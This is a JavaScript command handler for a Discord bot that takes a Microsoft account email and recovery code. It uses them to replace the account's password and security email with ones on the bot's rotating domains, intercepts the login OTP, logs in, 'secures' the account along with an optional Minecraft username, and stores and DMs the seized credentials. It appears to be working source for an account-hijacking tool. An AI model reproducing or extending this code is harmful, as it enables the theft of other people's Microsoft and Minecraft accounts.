const { ButtonBuilder, ButtonStyle, ActionRowBuilder, EmbedBuilder } = require('discord.js');
const recoveryCodeSecure = require('../../utils/secure/recoveryCodeSecure.js');
const { domains } = require("../../../config.json");
const generate = require('../../utils/generate');
const { getEmailDescription } = require('../../utils/utils/getEmailDescription.js');
const { getRotatedDomain, getRotateDomainLabel } = require("../../utils/emails/mailApiClient.js");
const { pickSecEmailProof } = require("../../utils/secure/otpRecoveryFlow.js");
const listAccount = require("../../utils/accounts/listAccount.js");
const login = require('../../utils/secure/login.js');
const { queryParams } = require("../../../db/database.js");
const secure = require('../../utils/secure/recodesecure.js');
const generateuid = require('../../utils/generateuid');
const getCredentials = require('../../utils/info/getCredentials.js');
const insertaccount = require("../../../db/insertaccount");
const statsembed = require("../../utils/stats/statsembed.js");
const mcregex = require("../../utils/utils/mcregex.js");
const { failedembed } = require('../../utils/embeds/embedhandler.js');
const sendotp = require("../../utils/secure/sendotp.js");
const { initializesecure, updateStatus } = require('../../utils/process/helpers.js');
const { createOwnedAction } = require('../../utils/security/authz.js');
const autonotifier = require('../../utils/secure/recode/autonotifier.js');

// helper to always return "Couldn't full-secure"
async function couldntFullSecure(interaction, data, reason, uid) {
    let recsecId = generate(32);
    await createOwnedAction(queryParams, {
        id: `${recsecId}`,
        action: `copyrec|${interaction.user.id}|${data.email2}|${data.secEmail}|${data.password}|${data.recoveryCode}`,
        ownerId: interaction.user.id
    });

    if (uid) {
        await updateStatus(uid, "status", `Failed: ${reason}`).catch(() => {});
    }

    const msg = {
        embeds: [
            new EmbedBuilder()
                .setTitle(`⚠️ Couldn't full-secure: ${reason}`)
                .setDescription("Account details below (click button to copy):")
                .addFields(
                    { name: "Email", value: "```\n" + data.email2 + "\n```", inline: true },
                    { name: "Security Email", value: "```\n" + data.secEmail + "\n```", inline: true },
                    { name: "Password", value: "```\n" + data.password + "\n```", inline: false },
                    { name: "Recovery Code", value: "```\n" + data.recoveryCode + "\n```", inline: false }
                )
                .setColor(0xe67e22)
        ],
        components: [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`copyrec|${recsecId}`)
                    .setLabel('📋 Copy Text')
                    .setStyle(ButtonStyle.Secondary)
            )
        ],
        ephemeral: true
    };

    await interaction.user.send(msg).catch(() => {});
    return interaction.editReply(msg).catch(() => {});
}

module.exports = {
    name: "recsecure",
    userOnly: true,
    callback: async (client, interaction) => {
        // 1. Acknowledge modal immediately to close dialog in Discord client
        try {
            await interaction.deferReply({ ephemeral: true });
        } catch (deferErr) {
            console.error('[RECSECURE] Error deferring reply:', deferErr.message);
        }

        const processStartTime = Date.now();

        // 2. Safe field extraction
        let email = "";
        let recoveryCode = "";
        let mcign = null;

        try {
            if (interaction.fields?.getTextInputValue) {
                try { email = interaction.fields.getTextInputValue("email"); } catch (e) {}
                try { recoveryCode = interaction.fields.getTextInputValue("auth"); } catch (e) {}
                try { mcign = interaction.fields.getTextInputValue("username"); } catch (e) {}
            }
            if (!email && interaction.components?.[0]?.components?.[0]?.value) {
                email = interaction.components[0].components[0].value;
            }
            if (!recoveryCode && interaction.components?.[1]?.components?.[0]?.value) {
                recoveryCode = interaction.components[1].components[0].value;
            }
            if (!mcign && interaction.components?.[2]?.components?.[0]?.value) {
                mcign = interaction.components[2].components[0].value;
            }
        } catch (extractErr) {
            console.error('[RECSECURE] Error extracting modal fields:', extractErr);
        }

        email = (email || "").trim();
        recoveryCode = (recoveryCode || "").trim();
        mcign = mcign ? mcign.trim() : null;

        if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
            return interaction.editReply({
                content: "❌ Please enter a valid email address!"
            }).catch(() => {});
        }
        if (!recoveryCode || !/^[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}$/.test(recoveryCode)) {
            return interaction.editReply({
                content: "❌ Please enter a valid 25-character recovery code (format: XXXXX-XXXXX-XXXXX-XXXXX-XXXXX)!"
            }).catch(() => {});
        }
        if (mcign && !mcregex(mcign)) {
            return interaction.editReply({
                content: "❌ Please enter a valid Minecraft username!"
            }).catch(() => {});
        }

        const defaultRotate = getRotateDomainLabel();
        let settings = await queryParams(`SELECT * FROM secureconfig WHERE user_id=?`, [interaction.user.id]);
        if (!settings || settings.length === 0) {
            await queryParams(`INSERT OR IGNORE INTO secureconfig (user_id, domain) VALUES (?, ?)`, [interaction.user.id, defaultRotate]);
            settings = await queryParams(`SELECT * FROM secureconfig WHERE user_id=?`, [interaction.user.id]);
            if (!settings || settings.length === 0) {
                return interaction.editReply({
                    content: `❌ Couldn't load your settings! Please report this to an admin.`
                }).catch(() => {});
            }
        }
        if (settings[0]?.domain && (settings[0].domain.includes('thapcamstore') || settings[0].domain.trim() === '' || (settings[0].domain.includes('Rotate') && settings[0].domain !== defaultRotate))) {
            queryParams(`UPDATE secureconfig SET domain = ? WHERE user_id = ?`, [defaultRotate, interaction.user.id]).catch(() => {});
            settings[0].domain = defaultRotate;
        }
        settings = settings[0];

        const uid = await generateuid();
        await initializesecure(uid);

        const rawPrefix = require("../../../config.json").prefix || "vinGr0up";
        const prefix = String(rawPrefix).toLowerCase();

        let chosenDomain = null;
        if (settings?.domain && !settings.domain.includes('rotate') && !settings.domain.includes('thapcamstore') && domains.includes(settings.domain)) {
            chosenDomain = settings.domain.toLowerCase();
        } else {
            chosenDomain = await getRotatedDomain();
        }
        const secEmail = `${prefix}${generate(10).toLowerCase()}@${chosenDomain}`;
        const password = generate(16);

        await updateStatus(uid, "email", email);
        await updateStatus(uid, "secemail", secEmail);
        await updateStatus(uid, "password", password);

        const embed = {
            title: `This account is being automatically secured, you will be dmed when finished`,
            color: 0x808080
        };

        const statusComponents = [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`status|${uid}`)
                    .setLabel('📊 Status')
                    .setStyle(ButtonStyle.Primary)
            )
        ];

        await interaction.editReply({
            embeds: [embed],
            components: statusComponents
        }).catch(console.error);

        let data = null;
        try {
            data = await recoveryCodeSecure(email, recoveryCode, secEmail, password);
            console.log('[REC_SECURE] recoveryCodeSecure completed with status:', data ? (typeof data === 'string' ? data : 'success') : 'failed');

            if (data === null) {
                return interaction.editReply({ content: `❌ Invalid email address`, embeds: [], components: [] }).catch(() => {});
            }
            if (data === 'tfa') {
                return interaction.editReply({ content: `❌ Cannot secure when 2FA is enabled.`, embeds: [], components: [] }).catch(() => {});
            }
            if (data === 'invalid') {
                return interaction.editReply({ content: `❌ Invalid Recovery Code!`, embeds: [], components: [] }).catch(() => {});
            }
            if (data === 'same') {
                return interaction.editReply({
                    content: `❌ You entered the same password or security email for securing or Microsoft is giving invalid responses!`,
                    embeds: [],
                    components: []
                }).catch(() => {});
            }
            if (data?.error) {
                return interaction.editReply({
                    content: `❌ An unexpected error occurred: ${data.error}`,
                    embeds: [],
                    components: []
                }).catch(() => {});
            }
            if (!data?.email2 || !data?.recoveryCode || !data?.secEmail || !data?.password) {
                console.error('Invalid data structure from recoveryCodeSecure:', JSON.stringify(data, null, 2));
                return interaction.editReply({
                    content: `❌ An unexpected error occurred: Invalid data structure from securing process`,
                    embeds: [],
                    components: []
                }).catch(() => {});
            }

            await updateStatus(uid, "recoverycode", data.recoveryCode);
            await autonotifier(settings?.subscribemail ?? 1, interaction.user.id, data.secEmail).catch(() => {});

            const time = Date.now();
            let profiles = await getCredentials(data.email2, false);

            if (!profiles?.Credentials?.OtcLoginEligibleProofs || profiles.Credentials.OtcLoginEligibleProofs.length === 0) {
                return couldntFullSecure(interaction, data, "Failed to find sec emails.", uid);
            }

            let secEmail1 = pickSecEmailProof(profiles.Credentials.OtcLoginEligibleProofs, data.secEmail);
            const otpSent = await sendotp(data.email2, secEmail1.data);

            const waitForOtp = async (startTime, secEmail, timeoutMs = 120000, intervalMs = 3000) => {
                const deadline = Date.now() + timeoutMs;
                while (Date.now() < deadline) {
                    try {
                        const code = await getEmailDescription(startTime, secEmail, true);
                        if (code) return code;
                    } catch (err) {
                        console.error("Error while fetching OTP:", err);
                    }
                    await new Promise(r => setTimeout(r, intervalMs));
                }
                return null;
            };

            let code = null;
            if (otpSent) {
                code = await waitForOtp(time, data.secEmail);
            }

            if (otpSent && code) {
                let host = null;
                try {
                    host = await login({ email: data.email2, id: secEmail1.data, code: code }, null);
                } catch (loginErr) {
                    console.error("[RECSECURE] Login error:", loginErr.message);
                }

                if (!host) {
                    return couldntFullSecure(interaction, data, "OTP login failed. Password & security email were changed successfully.", uid);
                }

                const processEndTime = Date.now();
                const rectaken = (processEndTime - processStartTime) / 1000;

                try {
                    const acc = await secure(host, settings, uid, mcign, {
                        preSecuredData: {
                            ...data,
                            initialRecoveryCode: recoveryCode
                        }
                    });
                    await insertaccount(acc, uid, interaction.user.id, settings.secureifnomc);

                    const failedmsg = await failedembed(acc, uid);
                    if (failedmsg.failed) {
                        await interaction.followUp(failedmsg.failedmsg).catch(() => {});
                        await interaction.user.send(failedmsg.failedmsg).catch(() => {});
                        return;
                    }

                    let timetaken = parseFloat(acc.timeTaken) + rectaken;
                    acc.timeTaken = Math.round(timetaken);

                    const msg = await listAccount(acc, uid, client, interaction);

                    await interaction.followUp({
                        ...msg,
                        ephemeral: true
                    }).catch(() => {});
                    await interaction.user.send(msg).catch(() => {});

                    return;
                } catch (secErr) {
                    console.error("[RECSECURE] Error in secure():", secErr);
                    return couldntFullSecure(interaction, data, `Securing incomplete: ${secErr.message}`, uid);
                }
            } else {
                let reason;
                if (!otpSent) {
                    reason = "Couldn't send OTP code!";
                } else if (!code) {
                    reason = "Microsoft sent no code email or it wasn't captured in time!";
                } else {
                    reason = "Couldn't extract code from email!";
                }
                return couldntFullSecure(interaction, data, reason, uid);
            }
        } catch (err) {
            console.error('[RECSECURE] Unexpected error:', err);
            if (data?.email2 && data?.password) {
                return couldntFullSecure(interaction, data, err.message, uid);
            }
            await interaction.editReply({
                content: `❌ An unexpected error occurred during securing: ${err.message}`,
                embeds: [],
                components: []
            }).catch(() => {});
        }
    }
};